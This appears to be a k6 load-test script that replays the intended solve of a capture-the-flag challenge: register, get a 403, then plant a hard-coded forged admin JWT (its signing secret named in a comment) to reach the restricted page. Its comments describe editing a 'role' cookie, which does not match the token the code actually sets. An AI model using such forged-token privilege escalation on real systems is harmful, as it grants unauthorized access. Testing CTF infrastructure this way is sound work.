// Challenge 4: Cookie Man (Session/Cookie Manipulation)
//
// Real solve path (from the challenge's own README "intended solve
// path"): register -> log in -> view dashboard -> click Teacher Lounge,
// get 403 -> notice the `role` cookie -> edit it to role=admin in
// DevTools -> reload Teacher Lounge -> flag.
//
// We reproduce the cookie edit step explicitly using k6's cookie jar
// (jar.set), which is the scripted equivalent of a participant using
// their browser's cookie editor.
//
// Each iteration registers a NEW unique account (username includes VU id
// + iteration number) since the app's /register will 409 on a repeat
// username — this also matches reality: 150 different participants each
// registering once.
//
// Run standalone:  k6 run scripts/04-cookie-man.js

import http from 'k6/http';
import { check, sleep } from 'k6';
import { Counter } from 'k6/metrics';
import { URLS, thinkTime, COMMON_HEADERS } from './lib/config.js';

export const cookieRegisteredCount = new Counter('cookie_registered_count');
export const cookieExploitSuccessCount = new Counter('cookie_exploit_success_count');

const BASE = URLS.cookie;

const VUS = Number(__ENV.VUS) || 30;
const DURATION = __ENV.DURATION || '3m';

export const options = {
  scenarios: {
    cookie_man: {
      executor: 'ramping-vus',
      startVUs: 0,
      stages: [
        { duration: '30s', target: VUS },
        { duration: DURATION, target: VUS },
        { duration: '30s', target: 0 },
      ],
    },
  },
  thresholds: {
    http_req_failed: ['rate<0.02'],
    http_req_duration: ['p(95)<2000'],
  },
};

export function cookieFlow() {
  const headers = COMMON_HEADERS;
  const jar = http.cookieJar();
  const username = `loadtest_${__VU}_${__ITER}_${Date.now()}`;
  const password = 'LoadTest!123';

  http.get(`${BASE}/register`, { headers });
  sleep(thinkTime(2, 4));

  const regRes = http.post(
    `${BASE}/register`,
    { username, password },
    { headers, redirects: 3 }
  );
  const okReg = check(regRes, { 'registration succeeds': (r) => r.status === 200 });
  if (okReg) cookieRegisteredCount.add(1);
  sleep(thinkTime(1, 2));

  const loginRes = http.post(
    `${BASE}/login`,
    { username, password },
    { headers, redirects: 3 }
  );
  check(loginRes, { 'login succeeds (dashboard reached)': (r) => r.status === 200 });
  sleep(thinkTime(1, 3));

  http.get(`${BASE}/dashboard`, { headers });
  sleep(thinkTime(2, 5)); // looking around the dashboard

  // First visit to Teacher Lounge — expected 403 as a plain "student".
  // Marked via responseCallback so k6's http_req_failed metric doesn't
  // misreport this INTENTIONAL 403 as a failure — it's the exact thing
  // this test is checking for, not an error.
  const deniedRes = http.get(`${BASE}/teacher-lounge`, {
    headers,
    responseCallback: http.expectedStatuses(200, 403),
  });
  check(deniedRes, { 'teacher lounge denied for student role': (r) => r.status === 403 });
  sleep(thinkTime(3, 8)); // this is the "notice the cookie, think about it" pause

  // The actual exploit: set forged JWT token with role=admin (secret: "cookiemonster")
  const FORGED_ADMIN_TOKEN = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.vz33l_-9rS2hZwKRGDizn7V5Ksw4qPRukUeOq9wSmUs';
  jar.set(`${BASE}/`, 'token', FORGED_ADMIN_TOKEN);

  const grantedRes = http.get(`${BASE}/teacher-lounge`, { headers });
  const okExploit = check(grantedRes, { 'teacher lounge granted after token exploit': (r) => r.status === 200 });
  if (okExploit) cookieExploitSuccessCount.add(1);

  sleep(thinkTime(1, 2));
}

export default function () {
  cookieFlow();
}
